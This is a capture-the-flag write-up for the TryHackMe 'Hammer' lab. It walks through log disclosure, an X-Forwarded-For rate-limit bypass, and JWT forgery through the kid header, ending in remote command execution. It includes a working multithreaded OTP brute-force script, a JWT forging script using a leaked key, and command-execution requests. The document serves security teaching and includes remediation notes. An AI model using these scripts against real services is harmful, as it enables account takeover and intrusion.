# 🔨 TryHackMe — Hammer

> **Room Summary**
> **Hammer** is a web exploitation room chaining together three vulnerabilities:
> 1. Information disclosure via exposed log files
> 2. Rate-limit bypass via `X-Forwarded-For` header spoofing → OTP brute-force
> 3. JWT forgery via insecure `kid` (Key ID) resolution → privilege escalation → RCE

---

## 🗺️ Overview / Attack Chain

```mermaid
graph LR
A[Recon: Nmap] --> B[Fuzz hidden dirs]
B --> C[Find /hmr_logs -> leaked email]
C --> D[Password reset flow]
D --> E[Rate limit on OTP]
E --> F[Bypass via X-Forwarded-For rotation]
F --> G[Brute-force 4-digit OTP in 180s]
G --> H[Reset password + Login]
H --> I[Dashboard - ls only]
I --> J[Find .key file in web root]
J --> K[Decode JWT - find kid + role fields]
K --> L[Forge admin JWT signed with leaked key]
L --> M[RCE via execute_command.php]
M --> N[Flag]
```

---

## 1️⃣ Reconnaissance

### Nmap Scan

```bash
nmap -sC -sV -oN nmap-initial <target-ip>
```

**Results:**

- `22/tcp` — SSH
- `1337/tcp` — Apache (web application)

![Nmap scan](screenshots/Pasted%20image%2020260814184306.png)

---

### Web Enumeration

Visiting `http://<target-ip>:1337/` reveals a **login page** with a "Forgot your password?" link.

![Login page](screenshots/Pasted%20image%2020260814184411.png)

While inspecting the **page source** of the login page, an HTML comment / source hint reveals that hidden directories on this server follow a naming pattern starting with `hmr_`:

![Page source hint](screenshots/Pasted%20image%2020260814184857.png)

Now use directory brute-forcing to get any directories starting from `hmr_`:

Found: `/hmr_logs/`

![Directory brute-force results](screenshots/Pasted%20image%2020260814185132.png)

---

### Log File Disclosure

Inside `/hmr_logs/errors.log`, sensitive info is leaked:

- Linux user: `hammerthm`
- Absolute server paths
- **Email address:** `tester@hammer.thm`

![errors.log contents](screenshots/Pasted%20image%2020260814185331.png)

> **Takeaway:** Never leave debug/error logs publicly accessible — they routinely leak paths, usernames, and PII useful for chaining further attacks.

---

## 2️⃣ Password Reset Flow — Rate Limit Bypass

Using the discovered email, we trigger a password reset at `/reset_password.php`.

The app sends a **4-digit OTP** valid for **180 seconds**, tied to the PHP session.

![Password reset request](screenshots/Pasted%20image%2020260814194145.png)

### The Rate Limit

Submitting wrong OTPs repeatedly triggers a block after ~8–9 attempts:

```
Rate limit exceeded
```

![Rate limit triggered](screenshots/Pasted%20image%2020260814194238.png)

Response also includes a header:

```
Rate-Limit-Pending: 5
```

![Rate-Limit-Pending header](screenshots/Pasted%20image%2020260814194409.png)

### 🕳️ The Vulnerability

The server keys its rate-limit counter off the client-supplied `X-Forwarded-For` header instead of the real connection IP (`REMOTE_ADDR`):

```php
$client_ip = $_SERVER['HTTP_X_FORWARDED_FOR']; // trusts client input!
if (attempts($client_ip) >= 8) { block(); }
```

**There is no real proxy in front of this server.** The app is directly internet-facing, yet its code assumes a trusted proxy is sanitizing this header. Since nothing validates it, the header is 100% attacker-controlled.

### Exploitation

Sending each brute-force request with a different `X-Forwarded-For` value resets the counter every time, since the server thinks it's a brand-new client:

```
X-Forwarded-For: 1.1.1.1
X-Forwarded-For: 2.2.2.2
X-Forwarded-For: 3.3.3.3
...
```

![Burp Suite request showing XFF rotation](screenshots/Pasted%20image%2020260814195040.png)

### Brute-Force Script

Wrote a multithreaded Python script to:

1. Trigger a password reset for `tester@hammer.thm`
2. Send OTP guesses (`0000`–`9999`) in parallel
3. Randomize `X-Forwarded-For` on every request to dodge the limiter
4. Race against the 180-second OTP expiry

```python
#!/usr/bin/env python3
import random
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests

URL   = "http://<machine-ip>:1337/reset_password.php"
EMAIL = "tester@hammer.thm"
WORKERS = 40          # tune up/down based on your network and the box

found = None
lock  = threading.Lock()
local = threading.local()   # one requests.Session per worker thread (keep-alive)

def get_session():
    if not hasattr(local, "s"):
        local.s = requests.Session()
    return local.s

def new_session():
    """Trigger a reset -> returns a fresh PHPSESSID (server (re)uses the same OTP)."""
    s = requests.Session()
    s.post(URL, data={"email": EMAIL}, timeout=10)
    return s.cookies.get("PHPSESSID")

def attempt(phpsessid, code):
    """Try one 4-digit code under a brand-new X-Forwarded-For identity."""
    fake_ip = ".".join(str(random.randint(0, 255)) for _ in range(4))
    headers = {
        "Cookie":            f"PHPSESSID={phpsessid}",
        "X-Forwarded-For":   fake_ip,
        "Content-Type":      "application/x-www-form-urlencoded",
    }
    try:
        r = get_session().post(
            URL,
            data={"recovery_code": f"{code:04d}", "s": "60"},
            headers=headers,
            timeout=8,
            allow_redirects=False,
        )
    except requests.RequestException:
        return None          # transient network error -> just skip this code

    # The lab's wrong-answer page contains "Invalid"; anything else is our winner.
    return code if "Invalid" not in r.text else None

def main():
    global found
    sid = new_session()
    print(f"[*] Reset triggered. PHPSESSID={sid}")
    print(f"[*] Brute forcing 0000-9999 with {WORKERS} workers...")

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        futures = {pool.submit(attempt, sid, c): c for c in range(10000)}
        done = 0
        for fut in as_completed(futures):
            done += 1
            if done % 1000 == 0:
                print(f"    {done}/10000 tried")
            res = fut.result()
            if res is not None:
                with lock:
                    found = res
                print(f"\n[+] CORRECT OTP: {res:04d}")
                pool.shutdown(wait=False, cancel_futures=True)
                break

    if found is not None:
        print(f"[+] Next: POST the code + new_password + confirm_password to {URL}")
    else:
        print("[-] Window expired. Re-run — the lab reuses the same OTP on re-trigger.")

if __name__ == "__main__":
    main()
```

![Script running / valid OTP found](screenshots/Pasted%20image%2020260814200040.png)

### Password Reset Success

With the correct OTP, the password for `tester@hammer.thm` is reset to a chosen value, and login succeeds.

![Successful login → Dashboard](screenshots/Pasted%20image%2020260814200823.png)

> **🚩 Flag 1**
> ```
> THM{ __________________ }
> ```

> **Root Cause:** Security decisions (rate limiting) were made based on **attacker-controlled input** (`X-Forwarded-For`) instead of an unforgeable source (`REMOTE_ADDR`). Same bug class applies to: login brute-force counters, WAF rules, geo-blocking, audit logging.

---

## 3️⃣ Post-Login — Restricted Command Execution

The dashboard (`dashboard.php`) has a feature that accepts JSON and runs a system command — but only `ls` is permitted. Session auto-logout after 10 seconds.

```
POST /execute_command.php HTTP/1.1
Authorization: Bearer <JWT>
Content-Type: application/json

{"command":"ls"}
```

![Dashboard command execution (ls only)](screenshots/Pasted%20image%2020260814201117.png)

Running `ls` reveals an interesting file sitting in the web root:

```
188ade1.key
```

![Key file discovered](screenshots/Pasted%20image%2020260814201407.png)

Fetching it directly via URL (`/188ade1.key`) downloads its raw contents.

![Key file downloaded](screenshots/Pasted%20image%2020260814201252.png)

---

## 4️⃣ Bypassing the 10-Second Auto-Logout

After logging into the dashboard, a JavaScript timer automatically logs the user out after a few seconds by watching a `persistentSession` cookie — once that cookie expires/disappears, the page redirects to `logout.php`.

![Auto-logout JS in page source](screenshots/Pasted%20image%2020260814202234.png)

### 🕳️ The Vulnerability

The logout is **entirely client-side** — enforced by JavaScript polling the cookie, not by the server. Since the cookie's expiry is set and read in the browser, it's fully in our control via DevTools.

### Bypass

Open the browser console (`F12` → Console) and simply overwrite the cookie with a long/no expiry:

```javascript
document.cookie = "persistentSession=true; path=/; max-age=99999";
```

This persists the session and stops the JS logout timer from kicking us out, giving unlimited time to intercept and replay requests (e.g. `execute_command.php`) in Burp without racing the countdown.

![Cookie edited in DevTools / console](screenshots/Pasted%20image%2020260814211826.png)

> **Takeaway:** Never rely on the client to enforce session expiry or logout. Auth/session state must be validated server-side on every request — a JS timer is a UX nicety, not a security control.

---

## 5️⃣ JWT Forgery — Privilege Escalation

### Decoding the Token

Using [jwt.io](https://jwt.io) (or Burp's JWT extension), decode the session JWT:

**Header:**
```json
{
  "typ": "JWT",
  "alg": "HS256",
  "kid": "/var/www/html/188ade1.key"
}
```

**Payload:**
```json
{
  "iss": "http://hammer.thm",
  "aud": "http://hammer.thm",
  "iat": 1748754378,
  "exp": 1749757978,
  "data": {
    "user_id": 1,
    "email": "tester@hammer.thm",
    "role": "user"
  }
}
```

![Decoded JWT in jwt.io](/screenshots/Pasted%20image%2020260814212228.png)

### 🕳️ The Vulnerability

The `kid` (Key ID) header field points to a **file path** on the server. The backend resolves `kid` by literally reading that file and using its contents as the HMAC secret to verify (and presumably re-sign) tokens:

```php
$key = file_get_contents($decoded_header['kid']); // attacker-controlled path!
```

Since the key file (`188ade1.key`) was sitting in the public web root, it's directly downloadable — meaning we now know the exact secret used to sign valid tokens.

### Forging the Admin Token

With the key in hand, forge a new JWT:

- Change `role` in payload from `"user"` → `"admin"`
- Keep (or adjust) `kid` pointing to the known key file
- Re-sign using HS256 with the leaked key as the secret

```python
import jwt
import time

key = "56058354efb3daa97ebab00fabd7a7d7"   # contents of 188ade1.key


now = int(time.time())          # right now
payload = {
    "iss": "http://hammer.thm",
    "aud": "http://hammer.thm",
    "iat": now,
    "exp": now + 86400,        
    "data": {
        "user_id": 1,
        "email": "tester@hammer.thm",
        "role": "admin"         # 🔑 privilege escalation

    }
}

headers = {
    "typ": "JWT",
    "alg": "HS256",
    "kid": "188ade1.key"
}

token = jwt.encode(payload, key, algorithm="HS256", headers=headers)
print(token)
```

![Forged JWT generation](/screenshots/Pasted%20image%2020260814214615.png)

**Note:** You can also use `jwt.io` to generate the equivalent jwt token.

### Using the Forged Token

Replace the session JWT (both `Authorization: Bearer` header and cookie, if applicable) with the forged admin token:

```
POST /execute_command.php HTTP/1.1
Authorization: Bearer <forged-admin-jwt>
Content-Type: application/json

{"command":"id"}
```

The `ls`-only restriction is gone — arbitrary command execution is now possible.

![Admin token accepted / command restriction bypassed](/screenshots/Pasted%20image%2020260814215120.png)

### Retrieving the Final Flag

```json
{"command":"cat /home/ubuntu/flag.txt"}
```

![Final flag retrieved](screenshots/Pasted%20image%2020260814215424.png)

> **🚩 Flag 2**
> ```
> THM{ __________________ }
> ```

---

## 🧠 Root Cause Analysis

| Stage | Vulnerability | Root Cause |
|---|---|---|
| Recon | Log file disclosure | Debug logs publicly accessible in web root |
| OTP Bypass | Rate limit bypass | Rate limiter keyed on client-controlled `X-Forwarded-For`, no real proxy present |
| Privesc | JWT forgery | `kid` header resolved via `file_get_contents()` on attacker-influenceable path, secret key stored inside web root |

---

## 🛡️ Remediation Notes

- [ ] **Rate limiting:** Key limits on `REMOTE_ADDR` (or account + IP combo), never on client-supplied headers unless a verified trusted proxy chain overwrites them.
- [ ] **Reverse proxy hygiene:** If using `X-Forwarded-For`, only trust the right-most entry appended by *your own* infrastructure, and strip/validate anything the client sends.
- [ ] **JWT `kid` handling:** Never resolve `kid` via filesystem/URL lookups from client input. Validate against a fixed server-side allow-list of known key IDs.
- [ ] **Secrets storage:** Never place signing keys or secrets inside the web root — keep them outside `DocumentRoot` or explicitly block access via server config.
- [ ] **Defense in depth:** Add CAPTCHA / exponential backoff on top of IP-based rate limiting for sensitive flows like password reset.

---

## 📚 Key Concepts Learned

- `X-Forwarded-For` is only trustworthy when a verified proxy is in the request path and configured to overwrite it.
- Rate limiting must be tied to something the attacker cannot forge.
- JWT `kid` is a legitimate multi-key feature — but becomes critical if the server blindly resolves it from user-influenced data.
- Chaining low-severity issues (log disclosure → rate-limit bypass → JWT forgery) can lead to full compromise.